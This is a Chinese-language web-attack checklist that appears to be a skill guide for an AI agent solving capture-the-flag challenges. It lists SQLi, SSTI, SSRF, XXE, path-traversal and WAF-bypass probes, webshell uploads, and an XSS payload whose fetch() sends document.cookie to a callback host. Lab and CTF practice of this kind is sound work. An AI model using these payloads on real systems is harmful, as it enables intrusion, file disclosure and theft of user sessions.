# Web Security Skill Checklist（Web 渗透实战清单）

工具组合：`http_client`（`session_name` 按角色持久 Cookie；默认 `follow_redirects=false`）、`browser_inspect`（JS 渲染/填表/真实浏览器 Cookie）、`callback_listener`（盲打回连）、`python_exec`（httpx/bs4/pyjwt 脚本）、`bash_exec`（curl）。

## Phase 0 测绘
- `http_client` GET `/` 开 `follow_redirects=true`；记指纹：`Server`/`X-Powered-By`/`Set-Cookie`/框架特征。
- 枚举路由与参数：爬链接/表单；`bash_exec` 下 JS 后 `grep -oE '"/[a-zA-Z0-9_/.-]+"'` 挖接口。
- 每个端点登记黑板 `target`（`surface_type=http_route`，`untested→probing`）。

## Phase 1 鉴权/会话/业务逻辑
- 登录流程用 `session_name` 罐（每角色一罐，`user`/`admin`）；`reset_session=true` 重测干净态。
- JWT：`python_exec` + pyjwt 免验解码；试 `alg=none`、弱密钥词表、`kid` 路径；核对 claims。
- IDOR/越权：换 id/角色/对象引用（`params`/`json_body`/`headers`），所有路由 × 所有角色罐重放（横向→纵向）。
- 业务逻辑：负数、跳步、改价改量。
- **并发竞争**：`python_exec` 并发请求（httpx AsyncClient/多线程）打双花/限购/TOCTOU，脚本 `save_name` 复用。

## Phase 2 注入族（最小探测 → 确认升级）
- SQLi：`'`、`' OR 1=1--`、`' AND SLEEP(3)--`；判 oracle 类型（报错/布尔/延时）。**盲注一律 `python_exec` 按字符二分**（ASCII 32-126 折半，~7 请求/字符），禁止手猜；提取脚本 `save_name`。
- WAF 拦关键字时按序换编码：URL/双重编码 → 大小写混排 → `/**/` 注释 → unicode → chunked 分块 → HPP（`?id=1&id=1'`）。
- SSTI：`{{7*7}}` / `${7*7}` / `<%=7*7%>` 定位引擎 → 对应 RCE 链。
- SSRF：探测 `http://127.0.0.1:<port>/`、`http://169.254.169.254/`、`file://`、`gopher://`；**盲 SSRF 用 `callback_listener` 实证**（start → 注入回调 URL → poll）。
- XXE：`<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`；OOB 版走 `callback_listener`。
- 反序列化：报错/头指纹定栈（Java/PHP/Python/.NET），`python_exec` 造 payload（pickle/`yaml.load`/PHP unserialize）。
- 文件上传：后缀/Content-Type/魔数绕过 → webshell 或 SVG-XSS；`http_client` 确认后 `browser_inspect` 验证。
- 路径穿越/LFI：`../../../../etc/passwd` 及编码变体；日志投毒或 `/proc/self/environ` 升 RCE。

## Phase 3 XSS 与 Bot 验证
- 存储/反射 XSS：`browser_inspect navigate` + `js_expr`（如 `document.cookie`）或 Console 输出确认。
- 有管理员 Bot 访问你的链接：`callback_listener start` → 注入 `<script>fetch('http://<回调URL>/c?d='+encodeURIComponent(document.cookie))</script>` → `poll` 收 Cookie → 用 `http_client` 罐或 `browser_inspect cookies` 复用。

## Phase 4 WAF 与多 Flag 节奏
- 先指纹 WAF（错误页/响应头）；每次只换一种绕过，逐项验证；`python_exec` 循环加 `sleep` 降噪。
- `PARTIAL FLAG ACCEPTED` → 回黑板目标清单继续：子域/其他角色/管理面板/API 往往各藏一 Flag；全部用工具实证后再 `submit_flag`。
